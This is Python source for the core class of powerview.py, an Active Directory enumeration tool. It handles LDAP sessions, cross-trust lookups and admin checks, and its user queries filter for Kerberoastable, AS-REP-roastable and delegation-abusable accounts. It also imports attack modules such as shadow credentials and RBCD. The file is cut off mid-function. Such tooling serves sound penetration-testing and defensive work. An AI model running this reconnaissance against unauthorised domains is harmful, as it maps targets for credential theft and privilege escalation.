#!/usr/bin/env python3
from powerview.utils.session import session_lock, session_locked
from binascii import unhexlify
from typing import List, Optional
import importlib

from powerview.utils.helpers import *
from powerview.utils.query_cache import QueryCache
from powerview.utils.colors import bcolors
from powerview.utils.schema import SchemaAttributeResolver, SchemaFeatureVariant, SchemaCatalog
from powerview.utils.constants import (
	WELL_KNOWN_SIDS,
	resolve_WellKnownSID,
	SERVICE_TYPE,
	SERVICE_START_TYPE,
	SERVICE_ERROR_CONTROL,
	SERVICE_STATUS,
	SERVICE_WIN32_EXIT_CODE,
	DMSA_DELEGATED_MSA_STATE,
	MSGBOX_TYPE
)
from powerview.lib.dns import (
	DNS_RECORD,
	DNS_RPC_RECORD_A,
	DNS_UTIL,
)
from powerview.lib.resolver import (
	UAC,
	LDAP
)
from powerview.lib.ldap3.extend import CustomExtendedOperationsRoot

from io import BytesIO

import ldap3
from ldap3.utils.dn import escape_rdn, safe_rdn
from ldap3 import ALL_ATTRIBUTES
from ldap3.protocol.microsoft import security_descriptor_control, show_deleted_control, extended_dn_control
from ldap3.extend.microsoft import modifyPassword
from ldap3.utils.conv import escape_filter_chars
import re
import inspect
import sys
import random
import time
import contextlib

_LAZY_IMPORTS = {
	'srvs': ('impacket.dcerpc.v5.srvs', None),
	'wkst': ('impacket.dcerpc.v5.wkst', None),
	'scmr': ('impacket.dcerpc.v5.scmr', None),
	'rprn': ('impacket.dcerpc.v5.rprn', None),
	'samr': ('impacket.dcerpc.v5.samr', None),
	'constants': ('impacket.krb5.constants', None),
	'Principal': ('impacket.krb5.types', 'Principal'),
	'getKerberosTGT': ('impacket.krb5.kerberosv5', 'getKerberosTGT'),
	'NetrDfsRemoveStdRoot': ('powerview.lib.dfsnm', 'NetrDfsRemoveStdRoot'),
	'MSRPC_UUID_DFSNM': ('powerview.lib.dfsnm', 'MSRPC_UUID_DFSNM'),
	'NULL': ('impacket.dcerpc.v5.ndr', 'NULL'),
	'encryptSecret': ('impacket.crypto', 'encryptSecret'),
	'MSA': ('powerview.modules.msa', 'MSA'),
	'CAEnum': ('powerview.modules.ca', 'CAEnum'),
	'PARSE_TEMPLATE': ('powerview.modules.ca', 'PARSE_TEMPLATE'),
	'UTILS': ('powerview.modules.ca', 'UTILS'),
	'SCCM': ('powerview.modules.sccm', 'SCCM'),
	'SMBClient': ('powerview.modules.smbclient', 'SMBClient'),
	'GetUserSPNs': ('powerview.modules.kerberoast', 'GetUserSPNs'),
	'ASREProast': ('powerview.modules.asreproast', 'ASREProast'),
	'DACLedit': ('powerview.modules.dacledit', 'DACLedit'),
	'EDR': ('powerview.modules.products', 'EDR'),
	'GPO': ('powerview.modules.gpo', 'GPO'),
	'ExchangeEnum': ('powerview.modules.exchange', 'ExchangeEnum'),
	'ShadowCredential': ('powerview.modules.shadowcred', 'ShadowCredential'),
	'AccessControl': ('powerview.utils.accesscontrol', 'AccessControl'),
	'ACLEnum': ('powerview.modules.ldapattack', 'ACLEnum'),
	'ADUser': ('powerview.modules.ldapattack', 'ADUser'),
	'ObjectOwner': ('powerview.modules.ldapattack', 'ObjectOwner'),
	'RBCD': ('powerview.modules.ldapattack', 'RBCD'),
	'Trust': ('powerview.modules.ldapattack', 'Trust'),
	'ADWSError': ('powerview.lib.adws.error', 'ADWSError'),
	'RemoteOperations': ('powerview.lib.reg', 'RemoteOperations'),
	'SamrObject': ('powerview.lib.samr', 'SamrObject'),
	'EFS_UUID': ('powerview.lib.efs', 'EFS_UUID'),
	'TSHandler': ('powerview.lib.tsts', 'TSHandler'),
	'chardet': ('chardet', None),
}

def _lazy(name):
	ns = globals()
	if name in ns:
		return ns[name]
	mod_name, attr_name = _LAZY_IMPORTS[name]
	mod = importlib.import_module(mod_name)
	val = getattr(mod, attr_name) if attr_name else mod
	ns[name] = val
	return val

def __getattr__(name):
	if name in _LAZY_IMPORTS:
		return _lazy(name)
	raise AttributeError(f"module {__name__!r} has no attribute {name!r}")


LAPS_SCHEMA_VARIANTS = (
	SchemaFeatureVariant(
		name="legacy Microsoft LAPS",
		marker_attribute="ms-Mcs-AdmPwdExpirationTime",
		properties=("ms-Mcs-AdmPwd",),
	),
	SchemaFeatureVariant(
		name="Windows LAPS",
		marker_attribute="msLAPS-PasswordExpirationTime",
		properties=("msLAPS-Password", "msLAPS-EncryptedPassword"),
	),
)


class PowerView:
	@property
	@session_locked
	def ldap_session(self):
		connection = getattr(self, 'conn', None)
		session = getattr(connection, 'ldap_session', self._ldap_session)
		if session is not self._ldap_session:
			self._ldap_session = session
			self.ldap_server = connection.ldap_server
			if session is not None:
				self._initialize_attributes_from_connection()
		return session

	@ldap_session.setter
	def ldap_session(self, session):
		self._ldap_session = session

	@property
	def configuration_dn(self):
		value = getattr(self, '_configuration_dn', None)
		return value if value else f"CN=Configuration,{self.root_dn}"

	@configuration_dn.setter
	def configuration_dn(self, value):
		self._configuration_dn = value

	def __init__(self, conn, args, target_server=None, target_domain=None, log_handler=None):
		self.conn = conn
		self.args = args
		self.log_handler = log_handler
		
		if target_domain:
			self.domain = target_domain
		else:
			self.domain = self.conn.get_domain()
		
		if hasattr(conn, 'ldap_server') and hasattr(conn, 'ldap_session') and conn.ldap_server and conn.ldap_session and not conn.ldap_session.closed:
			self.ldap_server = conn.ldap_server
			self.ldap_session = conn.ldap_session
			logging.debug(f"Reusing existing LDAP session for domain {self.domain}")
		else:
			self.ldap_server, self.ldap_session = self.conn.init_ldap_session()

		self._initialize_attributes_from_connection()

		self.username = self.conn.username or args.username
		self.password = self.conn.password or args.password

		self.lmhash = self.conn.lmhash or args.lmhash
		self.nthash = self.conn.nthash or args.nthash
		self.auth_aes_key = self.conn.auth_aes_key or args.auth_aes_key
		self.nameserver = self.conn.nameserver or args.nameserver
		self.use_system_nameserver = self.conn.use_system_ns or args.use_system_ns
		self.dc_ip = self.conn.dc_ip or args.dc_ip
		self.use_kerberos = self.conn.use_kerberos or args.use_kerberos
		self.target_server = target_server

		self.is_admin = False
		if not target_domain and not args.no_admin_check:
			self.is_admin = self._check_admin_status()

		self.domain_instances = {}
		self._unreachable_domains = {}
		self._parent_powerview = None  # Set by get_domain_powerview() for cross-domain instances
		self.plugin_registry = None

		# API server
		if not target_domain and getattr(self.args, 'web', False) and self.ldap_session:
			try:
				from powerview.web.api.server import APIServer
				self.api_server = APIServer(self, host=self.args.web_host, port=self.args.web_port)
				self.api_server.start()
			except ImportError:
				logging.warning("Web interface dependencies not installed. Web interface will not be available.")

		# MCP server
		if not target_domain and getattr(self.args, 'mcp', False) and self.ldap_session:
			try:
				from powerview.mcp import MCPServer
				
				logging.info(f"Initializing MCP server with name '{args.mcp_name}' on {args.mcp_host}:{args.mcp_port}")
				self.mcp_server = MCPServer(
					powerview=self,
					name=self.args.mcp_name,
					host=self.args.mcp_host,
					port=self.args.mcp_port,
					path=self.args.mcp_path
				)
				self.mcp_server.start()
			except ImportError as e:
				logging.error(f"MCP error: {str(e)}")
				sys.exit(1)
			except AttributeError as e:
				logging.error(f"Error initializing MCP server: The MCP SDK API appears to be incompatible")
				logging.error(f"Please ensure you have the correct version of the MCP SDK installed")
				logging.error(f"Try installing from the GitHub repository: pip install powerview[mcp]")
				if args.stack_trace:
					raise
				sys.exit(1)
			except Exception as e:
				logging.error(f"Error initializing MCP server: {str(e)}")
				if args.stack_trace:
					raise
				sys.exit(1)

	def _initialize_attributes_from_connection(self):
		self.custom_paged_search = CustomExtendedOperationsRoot(self.ldap_session, server=self.ldap_server, no_cache=self.args.no_cache, no_vuln_check=self.args.no_vuln_check, use_adws=self.args.use_adws, raw=self.args.raw)
		if not hasattr(self.ldap_session, 'extend'):
			self.ldap_session.extend = type('ExtendedOperations', (), {'standard': type('StandardOperations', (), {})()})()
		self.ldap_session.extend.standard.paged_search = self.custom_paged_search.standard.paged_search
		self.ssl = self.ldap_session.server.ssl
		self.naming_contexts = self.ldap_server.info.naming_contexts
		self.forest_dn = self.ldap_server.info.other["rootDomainNamingContext"][0] if isinstance(self.ldap_server.info.other["rootDomainNamingContext"], list) else self.ldap_server.info.other["rootDomainNamingContext"]
		self.root_dn = self.ldap_server.info.other["defaultNamingContext"][0] if isinstance(self.ldap_server.info.other["defaultNamingContext"], list) else self.ldap_server.info.other["defaultNamingContext"]
		self.configuration_dn = self.ldap_server.info.other["configurationNamingContext"][0] if isinstance(self.ldap_server.info.other["configurationNamingContext"], list) else self.ldap_server.info.other["configurationNamingContext"]
		self.schema_dn = self.ldap_server.info.other["schemaNamingContext"][0] if isinstance(self.ldap_server.info.other["schemaNamingContext"], list) else self.ldap_server.info.other["schemaNamingContext"]
		# Sync self.domain with the DC's actual domain from server info.
		# This handles the case where a cross-trust user (e.g. DEF\user) connects
		# to ABC's DC — args.domain would be 'def.local' but the DC serves 'abc.local'.
		server_domain = dn2domain(self.root_dn)
		if server_domain:
			self.domain = server_domain
		self.flatName = self.ldap_server.info.other["ldapServiceName"][0].split("@")[-1].split(".")[0] if isinstance(self.ldap_server.info.other["ldapServiceName"], list) else self.ldap_server.info.other["ldapServiceName"].split("@")[-1].split(".")[0]
		self.dc_dnshostname = self.ldap_server.info.other["dnsHostName"][0] if isinstance(self.ldap_server.info.other["dnsHostName"], list) else self.ldap_server.info.other["dnsHostName"]
		self.whoami = self.conn.who_am_i()

	def _resolve_identity_values(self, identity=None, args=None):
		value = identity
		if value is None and args is not None and hasattr(args, 'identity'):
			value = args.identity
		if value is None:
			return []
		if isinstance(value, list):
			items = value
		else:
			items = [value]
		cleaned = []
		seen = set()
		for item in items:
			if item is None:
				continue
			if isinstance(item, str):
				item = item.strip()
				if not item:
					continue
			if item in seen:
				continue
			seen.add(item)
			cleaned.append(item)
		if '*' in cleaned and len(cleaned) > 1:
			return ['*']
		return cleaned

	def _build_identity_filter(self, identity_values, builder):
		filters = []
		for ident in identity_values or []:
			if ident is None:
				continue
			filters.append(builder(ident))
		if not filters:
			return ""
		if len(filters) == 1:
			return filters[0]
		return "(|" + "".join(filters) + ")"

	def _resolve_schema_feature(self, feature_name, variants):
		"""Resolve an optional directory feature against the active schema."""
		resolver = SchemaAttributeResolver.from_server(self.ldap_server)
		resolved = resolver.resolve_feature(variants)

		if not resolver.available:
			logging.warning(
				f"[Schema] Cannot determine {feature_name} support because "
				"the server did not provide schema information"
			)
		elif not resolved:
			logging.warning(
				f"[Schema] The connected directory does not advertise {feature_name} attributes"
			)
		else:
			variant_names = ", ".join(variant.name for variant in resolved.variants)
			logging.debug(f"[Schema] Detected {feature_name} variant(s): {variant_names}")

		return resolved

	def add_domain_connection(self, domain):
		"""Add a domain connection to the pool"""
		try:
			self.conn.add_domain_connection(domain)
			return True
		except Exception as e:
			logging.error(f"Failed to add domain {domain} to pool: {str(e)}")
			return False

	def get_domain_connection(self, domain=None):
		"""Get connection for specified domain"""
		return self.conn.get_domain_connection(domain)

	def get_object_across_domains(self, identity=None, properties=None, target_domain=None):
		objects = []
		for domain in self.get_domaintrust(
			identity=target_domain,
			properties=['name'],
			no_cache=True,
		):
			trust_name = domain.get('attributes',{}).get('name',None)
			if trust_name:
				try:
					domain_conn = self.get_domain_connection(trust_name)
					temp_powerview = PowerView(domain_conn, self.args, target_domain=trust_name)
					objects.extend(temp_powerview.get_domainobject(
						identity=identity,
						properties=properties or ['name', 'objectSid', 'distinguishedName', 'objectCategory'],
					))
				except Exception as e:
					logging.error(f"Failed to query domain {trust_name}: {str(e)}")
					continue
		return objects

	def _is_cross_trust_user(self):
		"""Check if the authenticated user belongs to a different domain than the connected DC."""
		if "\\" not in self.whoami:
			return False
		return self.whoami.split('\\')[0].upper() != self.flatName.upper()

	def _resolve_current_user(self, properties=None, caller=""):
		"""Resolve the current authenticated user, handling cross-trust scenarios.

		When a user from domain B authenticates to domain A's DC, the user
		object only exists in domain B. For cross-trust users, we must search
		the user's home domain directly — searching locally would either fail
		(user not found) or return the wrong user (same sAMAccountName exists
		in both domains, e.g. 'Administrator').
		"""
		if properties is None:
			properties = ['objectSid']
		username = self.whoami.split('\\')[1] if "\\" in self.whoami else self.whoami

		# Cross-trust user: search their home domain directly, never local
		if self._is_cross_trust_user():
			user_netbios = self.whoami.split('\\')[0].upper()
			user_domain = None
			try:
				trusts = self.get_domaintrust(properties=['name', 'flatName'], no_cache=True)
				for trust in trusts:
					attrs = trust.get("attributes", {})
					if attrs.get("flatName", "").upper() == user_netbios:
						user_domain = attrs.get("name")
						break
			except Exception as e:
				logging.debug(f"[{caller}] Failed to enumerate trusts: {str(e)}")

			if not user_domain:
				logging.debug(f"[{caller}] Could not resolve home domain for {self.whoami}")
				return []

			logging.debug(f"[{caller}] Cross-trust user {username}, searching home domain {user_domain}")
			try:
				domain_pv = self.get_domain_powerview(user_domain, max_retries=1)
				entries = domain_pv.get_domainobject(
					ldap_filter=f"(sAMAccountName={username})",
					properties=properties,
					no_cache=True
				)
				if entries:
					logging.debug(f"[{caller}] Found user {username} in {user_domain}")
					return entries
			except Exception as e:
				logging.warning(f"[{caller}] Home-domain lookup to {user_domain} failed: {str(e)}")
			return []

		# Local user: search the connected domain
		return self.get_domainobject(
			ldap_filter=f"(sAMAccountName={username})",
			properties=properties
		)

	def get_domain_sid(self):
		"""
		Returns the domain SID for the current domain.
		
		Returns:
			String: The domain SID.
		"""
		entries = self.get_domainobject(
			properties=['objectSid'],
			searchbase=self.root_dn,
			search_scope=ldap3.BASE,
			no_vuln_check=True,
		)
		return entries[0]['attributes']['objectSid']

	def get_admin_status(self):
		return self.is_admin

	def get_server_dns(self):
		return self.dc_dnshostname

	def _resolve_host(self, host_inp: Optional[str], server: Optional[str] = None) -> Optional[str]:
		if not host_inp:
			return None
		host = host_inp
		domain = getattr(self, 'domain', None)
		if not is_ipaddress(host):
			if server and (not domain or server.casefold() != domain.casefold()):
				if host.casefold() != server.casefold() and not host.casefold().endswith(f".{server.casefold()}"):
					host = f"{host}.{server}"
			elif domain:
				if not is_valid_fqdn(host):
					host = f"{host}.{domain}"
		if getattr(self, 'use_kerberos', False):
			if is_ipaddress(host):
				logging.error('FQDN must be used for kerberos')
				return None
			return host
		if is_valid_fqdn(host):
			return host2ip(
				host,
				getattr(self, 'nameserver', None),
				3,
				use_system_ns=getattr(self, 'use_system_nameserver', False),
			)
		return host

	def _get_foreign_ldap_session(self, target_domain, timeout=10, local_failed=None):
		domain_key = target_domain.casefold()
		foreign_pv = self.domain_instances.get(domain_key)
		if foreign_pv and not foreign_pv.ldap_session.closed:
			return foreign_pv.ldap_session
		if self._parent_powerview and domain_key == self._parent_powerview.domain.casefold():
			return self._parent_powerview.ldap_session

		if local_failed is not None and domain_key in local_failed:
			raise ConnectionError(f"Domain {target_domain} unreachable (cached)")

		unreachable_cache = getattr(self, '_unreachable_domains', None)
		now = time.monotonic()
		if unreachable_cache is not None:
			expires_at = unreachable_cache.get(domain_key)
			if expires_at is not None:
				if now < expires_at:
					raise ConnectionError(f"Domain {target_domain} recently unreachable")
				unreachable_cache.pop(domain_key, None)

		try:
			try:
				domain_conn = self.conn.get_domain_connection(target_domain, timeout=timeout, max_retries=1)
			except TypeError:
				domain_conn = self.conn.get_domain_connection(target_domain)
			return domain_conn.ldap_session
		except Exception:
			if local_failed is not None:
				local_failed.add(domain_key)
			if unreachable_cache is not None:
				unreachable_cache[domain_key] = now + 60.0
			raise

	def get_domain_powerview(self, domain, max_retries=1):
		"""Get or create a PowerView instance for a specific domain with robust
		error handling and connection verification
		
		Args:
			domain (str): Target domain name
			
		Returns:
			PowerView: PowerView instance for the target domain
		"""
		if not domain or domain.lower() == self.domain.lower():
			return self
			
		domain = domain.lower()
		
		if domain in self.domain_instances:
			pv = self.domain_instances[domain]
			try:
				if not pv.ldap_session.closed:
					return pv
				else:
					logging.debug(f"Cached PowerView for domain {domain} has dead connection, recreating")
					del self.domain_instances[domain]
			except Exception as e:
				logging.debug(f"Error checking PowerView for domain {domain}, recreating: {str(e)}")
				if domain in self.domain_instances:
					del self.domain_instances[domain]
		
		attempts = max(1, int(max_retries))
		conn_retries = 2 if attempts == 1 else 1
		backoff_factor = 1.5
		retry_count = 0
		
		while retry_count < attempts:
			try:
				try:
					domain_conn = self.conn.get_domain_connection(domain, max_retries=conn_retries)
				except TypeError:
					domain_conn = self.conn.get_domain_connection(domain)
				
				if not hasattr(domain_conn, 'ldap_session') or not domain_conn.ldap_session:
					raise ConnectionError(f"Connection to domain {domain} doesn't have an initialized LDAP session")
				
				pv = PowerView(domain_conn, self.args, target_domain=domain, log_handler=self.log_handler)
				pv._parent_powerview = self  # Back-reference for foreign member resolution
				pv.plugin_registry = self.plugin_registry

				if pv.ldap_session.closed:
					raise ConnectionError(f"Created PowerView for {domain} but connection is not alive")
				
				self.domain_instances[domain] = pv
				logging.debug(f"Successfully created PowerView instance for domain {domain}")
				return pv
				
			except Exception as e:
				retry_count += 1
				if retry_count >= attempts:
					logging.error(f"Failed to create PowerView for domain {domain} after {attempts} attempts: {str(e)}")
					raise
				
				wait_time = (backoff_factor ** retry_count) * 0.5
				logging.debug(f"Retrying connection to {domain} in {wait_time:.2f} seconds (attempt {retry_count+1}/{attempts})")
				time.sleep(wait_time)

	def execute_in_domain(self, domain, func, *args, **kwargs):
		"""Execute a function in the context of a specific domain with robust error handling
		
		Args:
			domain (str): Target domain
			func (callable): Function to execute
			*args, **kwargs: Arguments to pass to the function
			
		Returns:
			The result of the function execution
		"""
		if not domain or domain.lower() == self.domain.lower():
			return func(*args, **kwargs)
		
		try:
			domain_pv = self.get_domain_powerview(domain)
			
			if not hasattr(domain_pv, func.__name__):
				raise AttributeError(f"Function {func.__name__} not found in PowerView for domain {domain}")
			
			result = getattr(domain_pv, func.__name__)(*args, **kwargs)
			return result
			
		except Exception as e:
			logging.error(f"Failed to execute {func.__name__} in domain {domain}: {str(e)}")
			if hasattr(self.args, 'stack_trace') and self.args.stack_trace:
				import traceback
				logging.debug(traceback.format_exc())
			raise

	@session_locked
	def execute(self, args):
		module_name = args.module

		# Try plugin command first, then core method
		cmd_name, cmd_info = (self.plugin_registry.find_command(module_name)
			if self.plugin_registry else (None, None))
		if cmd_info:
			func = cmd_info["func"]
			func_signature = inspect.signature(func)
			func_params = func_signature.parameters
			func_args = {k: v for k, v in vars(args).items() if k in func_params}
			func_args['pv'] = self
			if 'args' in func_params:
				func_args['args'] = args
			result = func(**func_args)
		else:
			method_name = module_name.replace('-', '_').lower()
			method = getattr(self, method_name, None)
			if not method:
				raise ValueError(f"Method {method_name} not found in PowerView")
			method_signature = inspect.signature(method)
			method_params = method_signature.parameters
			method_args = {k: v for k, v in vars(args).items() if k in method_params}
			if 'args' in method_params:
				method_args['args'] = args
			result = method(**method_args)

		return result

	def _check_admin_status(self):
		self.is_domainadmin = False
		self.is_admincount = False
		username = self.whoami.split('\\')[1] if "\\" in self.whoami else self.whoami

		# Skip admin check for cross-trust users — searching the local domain
		# would find a different user with the same sAMAccountName (e.g. both
		# domains have an "Administrator") and produce false results.
		if "\\" in self.whoami:
			user_netbios = self.whoami.split('\\')[0].upper()
			if user_netbios != self.flatName.upper():
				logging.debug(f"Skipping admin check for cross-trust user {self.whoami}")
				return False

		try:
			user_entry = self.ldap_session.extend.standard.paged_search(search_base=self.root_dn, search_filter=f"(&(sAMAccountName={username})(|(objectClass=user)(objectClass=computer)))", attributes=["distinguishedName", "adminCount"], generator=True, no_vuln_check=True)
			if len(user_entry) == 0:
				return False
			attrs = user_entry[0].get("attributes", {})
			user_dn = attrs.get("distinguishedName")
			if not user_dn:
				return False
			sids = []
			for attr in ("tokenGroups", "tokenGroupsGlobalAndUniversal", "tokenGroupsNoGCAcceptable"):
				try:
					entries = self.ldap_session.extend.standard.paged_search(user_dn, "(1.2.840.113556.1.4.2=*)", attributes=[attr], search_scope=ldap3.BASE, no_vuln_check=True)
					if not entries:
						continue
					values = entries[0].get("attributes", {}).get(attr)
					if not values:
						continue
					if isinstance(values, list):
						for v in values:
							if isinstance(v, str):
								sids.append(v)
							else:
								sids.append(LDAP.bin_to_sid(bytes(v)))
					else:
						if isinstance(values, str):
							sids.append(values)
						else:
							sids.append(LDAP.bin_to_sid(bytes(values)))
					if sids:
						break
				except Exception:
					continue
			for sid in sids:
				if sid.endswith("-512") or sid.endswith("-518") or sid.endswith("-519") or sid == "S-1-5-32-544":
					self.is_domainadmin = True
					break
			if self.is_domainadmin:
				logging.info(f"User {username} is a Domain Admin")
			else:
				raw_admin_count = attrs.get("adminCount", 0)
				if isinstance(raw_admin_count, list):
					raw_admin_count = raw_admin_count[0] if raw_admin_count else 0
				try:
					self.is_admincount = int(raw_admin_count or 0) != 0
				except (TypeError, ValueError):
					self.is_admincount = False
				if self.is_admincount:
					logging.info(f"User {username} has adminCount attribute set to 1. Might be admin somewhere somehow :)")
		except Exception:
			if self.args.stack_trace:
				raise
			else:
				logging.debug("Failed to check user admin status")
		return self.is_domainadmin or self.is_admincount

	def clear_cache(self) -> bool:
		logging.info("[Clear-Cache] Clearing cache")
		return QueryCache.invalidate_all()


	def get_domainuser(self, args=None, properties=None, identity=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False):
		def_prop = [
			'objectClass', 'servicePrincipalName', 'objectCategory', 'objectGUID', 'primaryGroupID', 'userAccountControl',
			'sAMAccountType', 'adminCount', 'cn', 'name', 'sAMAccountName', 'distinguishedName', 'mail',
			'description', 'lastLogoff', 'lastLogon', 'memberOf', 'objectSid', 'userPrincipalName', 
			'pwdLastSet', 'badPwdCount', 'badPasswordTime', 'msDS-SupportedEncryptionTypes', 'lastLogonTimestamp', 'department', 'title'
		]
		
		if args and hasattr(args, 'properties') and args.properties:
			properties = set(args.properties)
		else:
			properties = set(properties or def_prop)

		no_cache = args.no_cache if hasattr(args, 'no_cache') and args.no_cache else no_cache
		no_vuln_check = args.no_vuln_check if hasattr(args, 'no_vuln_check') and args.no_vuln_check else no_vuln_check
		raw = args.raw if hasattr(args, 'raw') and args.raw else raw
		controls = []

		if not searchbase:
			searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else self.root_dn 

		logging.debug(f"[Get-DomainUser] Using search base: {searchbase}")

		ldap_filter = ""
		identity_filter = ""

		identity_values = self._resolve_identity_values(identity, args)
		if identity_values:
			def build_identity_filter(value):
				if is_dn(value):
					return f"(distinguishedName={value})"
				if is_sid(value):
					return f"(objectSid={value})"
				return f"(|(sAMAccountName={value})(name={value})(cn={value}))"
			identity_filter = self._build_identity_filter(identity_values, build_identity_filter)

		if args:
			if hasattr(args, 'preauthnotrequired') and args.preauthnotrequired:
				logging.debug("[Get-DomainUser] Searching for user accounts that do not require kerberos preauthenticate")
				ldap_filter += f'(userAccountControl:1.2.840.113556.1.4.803:=4194304)'
			if hasattr(args, 'passnotrequired') and args.passnotrequired:
				logging.debug("[Get-DomainUser] Searching for user accounts that have PASSWD_NOTREQD set")
				ldap_filter += f'(userAccountControl:1.2.840.113556.1.4.803:=32)'
			if hasattr(args, 'admincount') and args.admincount:
				logging.debug('[Get-DomainUser] Searching for adminCount=1')
				ldap_filter += f'(admincount=1)'
			if hasattr(args, 'lockedout') and args.lockedout:
				logging.debug('[Get-DomainUser] Searching for locked out user')
				ldap_filter += '(lockoutTime>=1)'
			if hasattr(args, 'allowdelegation') and args.allowdelegation:
				logging.debug('[Get-DomainUser] Searching for users who can be delegated')
				ldap_filter += f'(!(userAccountControl:1.2.840.113556.1.4.803:=1048576))'
			if hasattr(args, 'disallowdelegation') and args.disallowdelegation:	
				logging.debug('[Get-DomainUser] Searching for users who are sensitive and not trusted for delegation')
				ldap_filter += f'(userAccountControl:1.2.840.113556.1.4.803:=1048576)'
			if hasattr(args, 'trustedtoauth') and args.trustedtoauth:
				logging.debug('[Get-DomainUser] Searching for users that are trusted to authenticate for other principals')
				ldap_filter += f'(userAccountControl:1.2.840.113556.1.4.803:=16777216)'
				properties.add('msds-AllowedToDelegateTo')
			if hasattr(args, 'rbcd') and args.rbcd:
				logging.debug('[Get-DomainUser] Searching for users that are configured to allow resource-based constrained delegation')
				ldap_filter += f'(msds-allowedtoactonbehalfofotheridentity=*)'
				properties.add('msDS-AllowedToActOnBehalfOfOtherIdentity')
			if hasattr(args, 'shadowcred') and args.shadowcred:
				logging.debug("[Get-DomainUser] Searching for users that are configured to have msDS-KeyCredentialLink attribute set")
				ldap_filter += f'(msDS-KeyCredentialLink=*)'
				properties.add('msDS-KeyCredentialLink')
			if hasattr(args, 'spn') and args.spn:
				logging.debug("[Get-DomainUser] Searching for users that have SPN attribute set")
				ldap_filter += f'(&(servicePrincipalName=*)(!(name=krbtgt)))'
			if hasattr(args, 'unconstrained') and args.unconstrained:
				logging.debug("[Get-DomainUser] Searching for users configured for unconstrained delegation")
				ldap_filter += f'(userAccountControl:1.2.840.113556.1.4.803:=524288)'
			if hasattr(args, 'enabled') and args.enabled:
				logging.debug("[Get-DomainUser] Searching for enabled user")
				ldap_filter += f'(!(userAccountControl:1.2.840.113556.1.4.803:=2))'
			if hasattr(args, 'disabled') and args.disabled:
				logging.debug("[Get-DomainUser] Searching for disabled user")
				ldap_filter += f'(userAccountControl:1.2.840.113556.1.4.803:=2)'
			if hasattr(args, 'password_expired') and args.password_expired:
				logging.debug("[Get-DomainUser] Searching for user with expired password")
				ldap_filter += f'(userAccountControl:1.2.840.113556.1.4.803:=8388608)'
			if hasattr(args, 'memberof') and args.memberof:
				logging.debug("[Get-DomainUser] Searching for user accounts that are members of a group")
				memberdn = args.memberof
				if not is_dn(memberdn):
					group = self.get_domaingroup(identity=memberdn, properties=["distinguishedName"])
					if len(group) == 0:
						logging.error(f"[Get-DomainUser] Group {memberdn} not found")
						return
					memberdn = group[0].get("attributes").get("distinguishedName")
				ldap_filter += f'(memberOf={escape_filter_chars(memberdn)})'
			if hasattr(args, 'department') and args.department:
				logging.debug("[Get-DomainUser] Searching for user accounts that are members of a department")
				ldap_filter += f'(department={escape_filter_chars_except_asterisk(args.department)})'
			if hasattr(args, 'ldapfilter') and args.ldapfilter:
				logging.debug(f'[Get-DomainUser] Using additional LDAP filter: {args.ldapfilter}')
				ldap_filter += f'{args.ldapfilter}'

		ldap_filter = f'(&(samAccountType=805306368){identity_filter}{ldap_filter})'

		logging.debug(f'[Get-DomainUser] LDAP search filter: {ldap_filter}')

		locked_only = bool(getattr(args, 'lockedout', False))
		requested = set(properties)
		if locked_only:
			properties = requested | {'msDS-User-Account-Control-Computed'}

		# in case need more then 1000 entries
		entries = self.ldap_session.extend.standard.paged_search(
			searchbase,
			ldap_filter,
			attributes=list(properties),
			paged_size = 1000,
			generator=True,
			search_scope=search_scope,
			no_cache=no_cache,
			no_vuln_check=no_vuln_check,
			raw=raw,
			controls=controls
		)
		if not locked_only:
			return entries
		# The lockout flag is only reported in this constructed attribute, which cannot be used in a search filter
		locked = []
		for entry in entries:
			computed = entry.get('attributes', {}).get('msDS-User-Account-Control-Computed')
			computed = computed[0] if isinstance(computed, list) and computed else computed
			try:
				flags = int(computed or 0)
			except (TypeError, ValueError):
				flags = 0
			if flags & 0x10:
				if 'msDS-User-Account-Control-Computed' not in requested and '*' not in requested:
					entry['attributes'].pop('msDS-User-Account-Control-Computed', None)
				locked.append(entry)
		return locked

	def get_localuser(self, computer_name, identity=None, port=445, args=None):
		SamrObject = _lazy('SamrObject')
		samr = _lazy('samr')
		entries = list()
		identity_values = self._resolve_identity_values(identity, args)

		if computer_name is None:
			computer_name = self.get_server_dns()

		computer_name = self._resolve_host(computer_name)
		if not computer_name:
			return

		samrobj = SamrObject(
			connection = self.conn,
			port = port
		)

		dce = samrobj.connect(computer_name)
		if dce is None:
			return
		samrh = None
		try:
			samrh = samrobj.open_handle(dce)

			rids = list()
			if identity_values:
				for ident in identity_values:
					rid = samrobj.get_object_rid(dce, samrh, ident)
					if rid is not None and rid not in rids:
						rids.append(rid)
				if not rids:
					return
			else:
				users = samrobj.get_all_local_users(dce, samrh)
				rids = [user['RelativeId'] for user in users]

			if not rids:
				logging.error("[Get-LocalUser] No RIDs found. Skipping...")
				return

			logging.debug("[Get-LocalUser] Found RIDs {}".format(rids))

			for rid in rids:
				user_info = samrobj.get_local_user(dce, samrh, rid)
				entries.append({'attributes': {
					'userName': user_info['UserName'],
					'userRID': rid,
					'fullName': user_info['FullName'],
					'homeDirectory': user_info['HomeDirectory'],
					'allowedWorkstation': user_info['WorkStations'] or 'All',
					'comment': user_info['AdminComment'],
					'accountActive': user_info['UserAccountControl'] & samr.USER_ACCOUNT_DISABLED != samr.USER_ACCOUNT_DISABLED,
					'passwordLastSet': get_time_string(user_info['PasswordLastSet']),
					'passwordExpires': get_time_string(user_info['PasswordMustChange']),
					'lastLogon': get_time_string(user_info['LastLogon']),
					'logonCount': user_info['LogonCount'],
					'localGroupMemberships': user_info['LocalGroups'],
					'globalGroupMemberships': user_info['GlobalGroups'],
				}})
			return entries
		finally:
			if samrh is not None:
				try:
					samr.hSamrCloseHandle(dce, samrh)
				except Exception:
					pass
			if dce is not None:
				try:
					dce.disconnect()
				except Exception:
					pass

	def get_domaincontroller(self, args=None, properties=None, identity=None, searchbase=None, search_scope=ldap3.SUBTREE, no_cache=False, no_vuln_check=False, raw=False):
		def_prop = [
			'cn',
			'distinguishedName',
			'instanceType',
			'whenCreated',
			'whenChanged',
			'name',
			'objectGUID',
			'userAccountControl',
			'badPwdCount',
			'badPasswordTime',
			'objectSid',
			'logonCount',
			'sAMAccountType',
			'sAMAccountName',
			'operatingSystem',
			'dNSHostName',
			'objectCategory',
			'msDS-SupportedEncryptionTypes',
			'msDS-AllowedToActOnBehalfOfOtherIdentity'
		]
		properties = args.properties if hasattr(args, 'properties') and args.properties else properties
		if not properties:
			properties = def_prop
		searchbase = args.searchbase if hasattr(args, 'searchbase') and args.searchbase else searchbase
